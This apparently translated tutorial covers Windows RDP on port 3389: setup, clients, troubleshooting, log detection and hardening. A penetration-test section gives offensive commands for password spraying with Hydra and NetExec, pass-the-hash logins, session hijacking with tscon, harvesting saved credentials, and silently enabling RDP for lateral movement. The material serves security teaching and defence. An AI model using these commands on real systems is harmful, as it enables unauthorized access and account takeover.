---
title: "RDP and port 3389: what it is, how to use and attack it"
description: RDP is Windows' remote desktop on port 3389. Learn how to turn it on, connect from PC, Mac and Linux, test its security and lock it down, step by step.
image: /porta-3389-rdp.webp
draft: false
date: 2027-01-01
categories:
  - networking
subcategories:
  - porte
tags:
  - rdp
  - bluekeep
slug: rdp
keyword: rdp
ai_label: translated
---
RDP (Remote Desktop Protocol) is the protocol that lets you use a Windows computer remotely, over port 3389. Here you'll turn it on, connect from any system, see how attackers go after it in a penetration test, and learn how to lock it down properly.

## What is RDP used for?

RDP stands for **Remote Desktop Protocol**, Microsoft's protocol for using another computer remotely: you see its screen, move its mouse and open its programs as if you were sitting in front of it. Windows calls the feature **Remote Desktop**.

Technicians use it to manage servers, and people working from home use it to get into their office PC. That's also why attackers care: with one valid password, they get a full desktop.

![An RDP connection goes through port 3389](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDM5MyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtZb3VyIFBDIHwgUmVtb3RlIFBDJnF1b3Q7LCAmcXVvdDsxICZndDsgMiB8IFJlcXVlc3Qgb24gcG9ydCAzMzg5JnF1b3Q7LCAmcXVvdDsyICZndDsgMSB8IEFza3MgZm9yIHVzZXJuYW1lIGFuZCBwYXNzd29yZCZxdW90OywgJnF1b3Q7MSAmZ3Q7IDIgfCBLZXlib2FyZCBhbmQgbW91c2UmcXVvdDssICZxdW90OzIgJmd0OyAxIHwgU2NyZWVuIGltYWdlJnF1b3Q7XV0iPgogIDxkZWZzPgogICAgPG1hcmtlciBpZD0iYXJyb3ciIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZmZmZmYiLz4KICAgIDwvbWFya2VyPgogICAgPG1hcmtlciBpZD0iYXJyb3dSZWQiIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZjAxMDMiLz4KICAgIDwvbWFya2VyPgogIDwvZGVmcz4KICA8cmVjdCB3aWR0aD0iNTYwIiBoZWlnaHQ9IjM5MyIgZmlsbD0iIzZiMDAwMSIvPgogIDxsaW5lIHgxPSIxNDYiIHkxPSI3NSIgeDI9IjE0NiIgeTI9IjM4MSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSI0MTQiIHkxPSI3NSIgeDI9IjQxNCIgeTI9IjM4MSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxyZWN0IHg9IjE1OS45NTEiIHk9Ijg5IiB3aWR0aD0iMjQwLjA5NyIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjExMSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+MS4gUmVxdWVzdCBvbiBwb3J0IDMzODk8L3RleHQ+CiAgPGxpbmUgeDE9IjE0NiIgeTE9IjEzOCIgeDI9IjQxMCIgeTI9IjEzOCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMTAwLjI0NSIgeT0iMTYyIiB3aWR0aD0iMzU5LjUwOSIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjE4NCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+Mi4gQXNrcyBmb3IgdXNlcm5hbWUgYW5kIHBhc3N3b3JkPC90ZXh0PgogIDxsaW5lIHgxPSI0MTQiIHkxPSIyMTEiIHgyPSIxNTAiIHkyPSIyMTEiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjE2MC4zMzciIHk9IjIzNSIgd2lkdGg9IjIzOS4zMjciIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIyNTciIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjMuIEtleWJvYXJkIGFuZCBtb3VzZTwvdGV4dD4KICA8bGluZSB4MT0iMTQ2IiB5MT0iMjg0IiB4Mj0iNDEwIiB5Mj0iMjg0IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIxOTIuNjkzIiB5PSIzMDgiIHdpZHRoPSIxNzQuNjEzIiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMzMwIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj40LiBTY3JlZW4gaW1hZ2U8L3RleHQ+CiAgPGxpbmUgeDE9IjQxNCIgeTE9IjM1NyIgeDI9IjE1MCIgeTI9IjM1NyIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMjAiIHk9IjI0IiB3aWR0aD0iMjUyIiBoZWlnaHQ9IjUxIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIxNDYiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPllvdXIgUEM8L3RleHQ+CiAgPHJlY3QgeD0iMjg4IiB5PSIyNCIgd2lkdGg9IjI1MiIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iNDE0IiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5SZW1vdGUgUEM8L3RleHQ+Cjwvc3ZnPgo=)

## RDP port: 3389 TCP and UDP

The default port is **3389**. TCP opens the connection on its own. UDP, when available, makes the picture smoother.

On the internet, many admins move it to another number, for example the 33389. That cuts down bot noise, but a scan still finds it.

## How to turn on RDP on Windows 11 and 10

The PC you want to connect to needs **Windows Pro** or an enterprise edition. The one you connect from can run any edition, even Home.

1. Open **Settings → System → Remote Desktop**.
2. Turn the option on and click **Confirm**.
3. Note the PC name shown on the page.
4. Choose which users can sign in. Administrators can already do it.

> Don't open port 3389 on your home router to reach the PC from outside. Use a VPN first, then Remote Desktop.

### RDP Wrapper on Windows Home: worth it?

**RDP Wrapper** is an unofficial program that tries to enable Remote Desktop on Home editions. I wouldn't recommend it. The latest version came out in 2017, it can stop working after a Windows update, and some antivirus tools remove it. Better to move to Windows Pro or use another remote control program.

## How to connect to RDP from Windows, Mac and Linux

| Where you connect from | What to use |
| --- | --- |
| Windows | **Remote Desktop Connection**, already installed: search for `mstsc` |
| Mac, iPhone and iPad | **Windows App** by Microsoft |
| Android | **Remote Desktop** by Microsoft |
| Linux | FreeRDP or Remmina |

On Windows you can also open it from the terminal. If the port is different, write it after the colon:

```bash
# Windows computer (needs Windows Pro)
mstsc /v:192.168.56.20
# Port other than 3389
mstsc /v:192.168.56.20:3390
```

On Linux, with FreeRDP:

```bash
# Kali and Ubuntu
sudo apt install freerdp2-x11
xfreerdp /v:192.168.56.20 /u:alice /p:'Spring2027!' /cert:tofu
```

`/cert:tofu` accepts the certificate the first time and warns you if it changes later. Guides often mention `/cert:ignore`: it removes every warning, so use it only in a lab.

### Free RDP software

| Program | What it's for |
| --- | --- |
| **Remote Desktop Connection Manager** | Microsoft's tool for Windows, to manage RDP connections to many servers |
| **Remmina** | On Linux, opens RDP, VNC and SSH from a single window |
| **Apache Guacamole** | Opens RDP inside the browser, through a server of your own |
| **Chrome Remote Desktop** | Made by Google. It **doesn't use RDP** or port 3389. Handy from a phone too, and on Windows Home |

**Ctrl+Alt+Del** acts on your own computer, not the remote one. From Windows, inside the session, press **Ctrl+Alt+End**.

### RDP on Ubuntu: connecting to a Linux PC

It works the other way around too: you can get into a Linux computer with RDP. Install the **xrdp** server with `sudo apt install xrdp`. It needs a graphical desktop already in place. Then connect from Windows as you would to any other PC.

### Transferring files over RDP

The quickest way is copy and paste. For large files, map a folder from your PC: it appears in the session as a drive.

```bash
# Maps the local tools folder: it shows up in the session as a drive
xfreerdp /v:192.168.56.20 /u:alice /p:'Spring2027!' /drive:tools,/home/kali/tools +clipboard
```

From Windows, the same thing is under **Show Options → Local Resources → More → Drives**. Only do this with computers you trust: whoever controls the remote one can read the folder you mapped.

## Changing the RDP port

First, read the port in use from PowerShell as administrator:

```bash
Get-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp' -Name 'PortNumber'
```

Then choose a new one and open it in the firewall:

```bash
$port = 3390
Set-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp' -Name 'PortNumber' -Value $port
New-NetFirewallRule -DisplayName 'RDP TCP 3390' -Direction Inbound -Protocol TCP -LocalPort $port -Action Allow
New-NetFirewallRule -DisplayName 'RDP UDP 3390' -Direction Inbound -Protocol UDP -LocalPort $port -Action Allow
```

Restart the PC and connect by adding the port. Changing the number is **not a defense**. It only means fewer automated attempts reach the service.

## RDP files: what they are and when they're dangerous

A `.rdp` file stores a connection's settings: address, user, screen, drives to share. Double-click it and you connect.

It's also a trick used in phishing. You get a `.rdp` file by email, open it, and your PC connects to the attacker's server, **sharing drives and clipboard**. Since April 2026, Windows shows a warning and leaves all sharing options off. Turn on only the ones you need.

If you distribute the files yourself, sign them. The first command test-signs without changing the file, the second writes the signature into it:

```bash
rdpsign /sha256 CERTIFICATE_THUMBPRINT /l office.rdp
rdpsign /sha256 CERTIFICATE_THUMBPRINT office.rdp
```

The signature tells you who created the file. It doesn't tell you the server is safe.

## RDP, VNC, RDS and VPN: the differences

| Name | What it is | When you need it |
| --- | --- | --- |
| **RDP** | Microsoft's protocol for using a PC remotely | Working on Windows |
| **RDS** | Windows Server features that deliver desktops and programs to many people. Uses RDP | Companies with many users |
| VNC | Shows the screen of almost any system | Helping someone sitting at the PC |
| **VPN** | Connects your PC to a network, not to a screen | Reaching the office before using RDP |

## RDP not working: what to check

On the remote computer, from an admin prompt:

```bash
# 0 = Remote Desktop on, 1 = off
reg query "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections
# The rdp-tcp line must be listening
qwinsta
# Which process uses the port
netstat -ano | findstr ":3389"
```

| Problem | Likely cause | What to do |
| --- | --- | --- |
| The connection times out | Firewall, PC off or wrong address | Check that the port answers from the same network |
| Error `0x204` from Mac or phone | The remote PC isn't responding | Check that Remote Desktop is on and the firewall lets it through |
| `fDenyTSConnections` goes back to 1 | A group policy overwrites it | Change the policy, not the registry |
| `rdp-tcp` is not listening | The TermService service is stopped | Restart it |
| Password rejected | User not authorized or empty password | Add the user to the Remote Desktop Users group |

## RDP in a penetration test: port 3389

The first step is understanding what's behind the port and which login methods it accepts:

```bash
nmap -Pn -sV -p 3389 --script rdp-enum-encryption,rdp-ntlm-info 192.168.56.20
```

```text
PORT     STATE SERVICE       VERSION
3389/tcp open  ms-wbt-server xrdp
| rdp-enum-encryption: 
|   Security layer
|     CredSSP (NLA): SUCCESS
|     CredSSP with Early User Auth: SUCCESS
|     Native RDP: SUCCESS
|     RDSTLS: SUCCESS
|     SSL: SUCCESS
|   RDP Encryption level: High
|     128-bit RC4: SUCCESS
|_  RDP Protocol Version:  RDP 5.x, 6.x, 7.x, or 8.x server
```

This is the output from a Linux test server of ours. **NLA** (authentication before the desktop) is there, but so is **Native RDP**, the old method: this server accepts both. If you only see CredSSP, NLA is mandatory. On Windows, the script `rdp-ntlm-info` can add the computer name, domain and version, without a password.

### Trying passwords without fooling yourself

In the lab we gave Hydra three passwords for the user `prova`. Only the third one was right.

```bash
hydra -t 1 -l prova -P passwords.txt rdp://192.168.56.20
```

```text
[WARNING] the rdp module is experimental. Please test, report - and if possible, fix.
[3389][rdp] host: 127.0.0.1   login: prova   password: sbagliata1
1 of 1 target successfully completed, 1 valid password found
```

Hydra flagged `sbagliata1` as valid, which was **wrong**. Its RDP module is experimental and gets confused with this server. Simple rule: a result counts only after a real login.

In a Windows domain, it's better to try **one password across many users**, so you don't lock out accounts:

```bash
# One password across many users
nxc rdp 192.168.56.0/24 -u users.txt -p 'Spring2027!' --continue-on-success
# Known pairs: first line with first line
nxc rdp 192.168.56.0/24 -u users.txt -p passwords.txt --no-bruteforce
```

First ask for the account lockout policy: after how many errors it kicks in and for how long. Once you find valid credentials, NetExec can save a screenshot as proof:

```bash
# Screenshot after login
nxc rdp 192.168.56.20 -u alice -p 'Spring2027!' --screenshot --screentime 5
```

### Logging in with the hash: Restricted Admin

RDP usually wants the real password. If **Restricted Admin** mode is enabled on the machine, the NTLM hash of an administrator is enough. It's pass the hash with a desktop:

```bash
xfreerdp /v:192.168.56.20 /u:administrator /pth:8846f7eaee8fb117ad06bdd830b7586c
```

If it's off and you already have another form of admin access, the value to change is this one. Note it in your report, and restore it at the end:

```bash
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /d 0 /t REG_DWORD
```

### RDP hijacking: taking over someone else's session

Closing the window without signing out leaves the session open. With **SYSTEM** permissions, you can take it over **without their password**:

```bash
# Who is connected and with which ID
query session
# As SYSTEM: move session 2 into yours
tscon 2 /dest:rdp-tcp#5
```

If a domain admin shows up in that list, you've found a route to the whole network. Their credentials may still be in memory, where Mimikatz reads them.

### Saved credentials and forgotten files

After a login, check what the user saved:

```bash
# Credentials saved by the user
cmdkey /list
# Connection files in user folders
dir C:\Users\*.rdp /s /b
```

`cmdkey` shows server and user names, not passwords. It still tells you where to go next.

### BlueKeep: checking for CVE-2019-0708

**BlueKeep** allows running code without a password. It hits unpatched Windows XP, Vista, 7, Server 2003, 2008 and 2008 R2. Windows 8, Server 2012 and later versions aren't affected. This module only checks:

```bash
msfconsole -q
use auxiliary/scanner/rdp/cve_2019_0708_bluekeep
set RHOSTS 192.168.56.20
run
```

Stop at the check. The exploit can crash the server with a blue screen, so run it only if the client asked for it in writing.

### Reaching RDP inside a network

Often 3389 is closed from outside and open inside. If you have [SSH](/en/articles/ssh/) access to a machine in the middle, create a tunnel:

```bash
ssh -L 13389:10.10.20.5:3389 alice@192.168.56.10
xfreerdp /v:127.0.0.1:13389 /u:bob
```

That's where lateral movement starts: moving from one computer to another with valid credentials. If you have an admin terminal but RDP is off, these commands turn it on:

```bash
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
netsh advfirewall firewall set rule group="@FirewallAPI.dll,-28752" new enable=Yes
```

It's a very visible change. If a terminal is enough, WinRM makes less noise.

### Sticky Keys: the back door on the login screen

When you press Shift five times, Windows opens `sethc.exe`. Anyone who's already an admin can make the command prompt launch in its place, with SYSTEM permissions and before login. It's a known way to **get back in later**. Check whether someone has done it:

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe"
```

If a `Debugger` value appears, someone has redirected that program. Also check that `sethc.exe` is still the file signed by Microsoft.

## Spotting an RDP attack in the logs

| Event | What it means | When to worry |
| --- | --- | --- |
| **4624** type 10 | Successful login with Remote Desktop | Unusual time or address |
| **4625** | Failed login | Many errors in a few minutes. With NLA, type 3 can show up |
| **4778** | Session reconnected | Reconnection without a new login |
| **4779** | Session disconnected | Useful for reconstructing timelines |

```bash
# Successful RDP logins: time, user, source address
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4624} -MaxEvents 2000 |
  Where-Object { $_.Properties[8].Value -eq 10 } |
  Select-Object TimeCreated, @{n='User';e={$_.Properties[5].Value}}, @{n='IP';e={$_.Properties[18].Value}}
# Failed logins counted per address
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4625} -MaxEvents 2000 |
  Group-Object { $_.Properties[19].Value } | Sort-Object Count -Descending
```

The clearest signal is the sequence: many **4625** from the same address, then a successful **4624**. The Terminal Services log also keeps connections and disconnections:

```bash
Get-WinEvent -LogName 'Microsoft-Windows-TerminalServices-LocalSessionManager/Operational' -MaxEvents 20 |
  Select-Object TimeCreated, Id, Message
```

## How to secure RDP

- **Never 3389 on the internet.** Go through a VPN or a Remote Desktop gateway.
- **Second factor** (MFA) for every login from outside.
- **Require NLA**, so the desktop opens only after login.
- **Few users** in the Remote Desktop Users group. Review it every month.
- **Account lockout** after a few errors, and different passwords for every local admin.
- **Close disconnected sessions** automatically after a short time. That stops session theft.
- **Firewall**: the port answers only to the addresses of the people who administer it.
- **Updates** installed, and RDP off where it isn't needed.

Server admins should connect with **Remote Credential Guard**: `mstsc /remoteGuard`. Credentials stay on your PC, so a compromised server can't steal them. It works with Kerberos, meaning inside a domain.

## Frequently asked questions

**Is RDP safe?** Yes, inside a protected, up-to-date network, with NLA and a second factor. Exposed on the internet with just one password, it's a favorite target.

**Is RDP like a VPN?** No. RDP lets you use a single computer, while a VPN connects you to a network. People often use them together.

**Does RDP use TCP or UDP?** Both, on port 3389. TCP is essential, and UDP improves smoothness.

**Can the person in front of the PC see what I'm doing?** Usually not. On personal Windows machines, the local screen locks while you're connected.

**How much does RDP cost?** Remote Desktop is included in Windows Pro, so it costs nothing extra. Be wary of sites offering “free RDP”: they're other people's servers, and whoever runs them can see your passwords and files.

## Sources

- [Microsoft: Use Remote Desktop](https://support.microsoft.com/en-us/windows/how-to-use-remote-desktop-5fe128d5-8fb1-7a23-3b8a-41e636865e8c)
- [Microsoft: Change the Remote Desktop port](https://learn.microsoft.com/en-us/windows-server/remote/remote-desktop-services/clients/change-listening-port)
- [Microsoft: Troubleshoot Remote Desktop](https://learn.microsoft.com/en-us/troubleshoot/windows-server/remote/rdp-error-general-troubleshooting)
